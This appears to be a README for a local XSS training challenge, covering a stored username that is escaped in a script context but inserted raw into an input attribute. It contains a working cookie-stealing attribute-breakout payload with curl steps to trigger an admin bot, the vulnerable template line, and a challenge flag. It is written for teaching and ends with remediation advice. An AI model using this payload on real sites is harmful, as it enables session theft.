# JSON/JS-Context Injection — Hard

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Hard — the JSON/script context is genuinely fixed; the same value leaks through a second context

## Real-World Context

This is one of the most common ways a "properly fixed" XSS finding
reopens months later: the fix was complete and correct *for the
context it addressed* — but the same underlying value gets rendered a
second time, somewhere else on the page, through a feature nobody
connected back to the original bug report. Every context a value is
written into needs its own escaping, every time, regardless of how
safe that same value was made in some other context.

## Objective

The `</script>` breakout is fully fixed — case-insensitive, no gaps.
Find the other place your username appears on the dashboard.

Flag: `FLAG{json_context_attribute_reuse_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11503
```

Visit: `http://localhost:11503`

## Tools to Use

- **Burp Suite** (Repeater) — confirm the script breakout is dead,
  then view the dashboard's full source for every place your username
  appears
- **curl** — set the payload and trigger/poll the review

## Hints

1. Confirm the medium-tier payload no longer breaks out of the
   `<script>` element.
2. The dashboard added a "quick rename" input, pre-filled with your
   current username. Check its raw HTML — is that value escaped for
   the attribute context it's sitting in?
3. A `"` closes the attribute early; a following `>` closes the `<input>`
   tag itself. From there, inject a fresh self-firing element.

## Curl Hints

```bash
PAYLOAD='" ><svg onload=fetch('"'"'/exfil?stolen='"'"'+document.cookie)>'

curl -s -X POST http://localhost:11503/set-username --data-urlencode "username=$PAYLOAD"

curl -s http://localhost:11503/flag-for-review
sleep 2
curl -s http://localhost:11503/check-solve
```

## What's Actually Happening (read after solving)

```js
<input name="username" value="${username}">   <!-- 🚨 zero escaping -->
```

The JSON/script-context fix is entirely correct and doesn't need to
change at all — it has nothing to do with this bug. This is a brand
new, independent injection point that happens to use the same stored
value. The lesson: fixing an XSS finding means auditing every place
that value is rendered, not just the one a bug report pointed at —
grep the codebase for every usage of a field before considering it
"fixed," and prefer templating systems with automatic, context-aware
escaping by default over manual string interpolation anywhere in the
codebase, not just the spot that got reported.
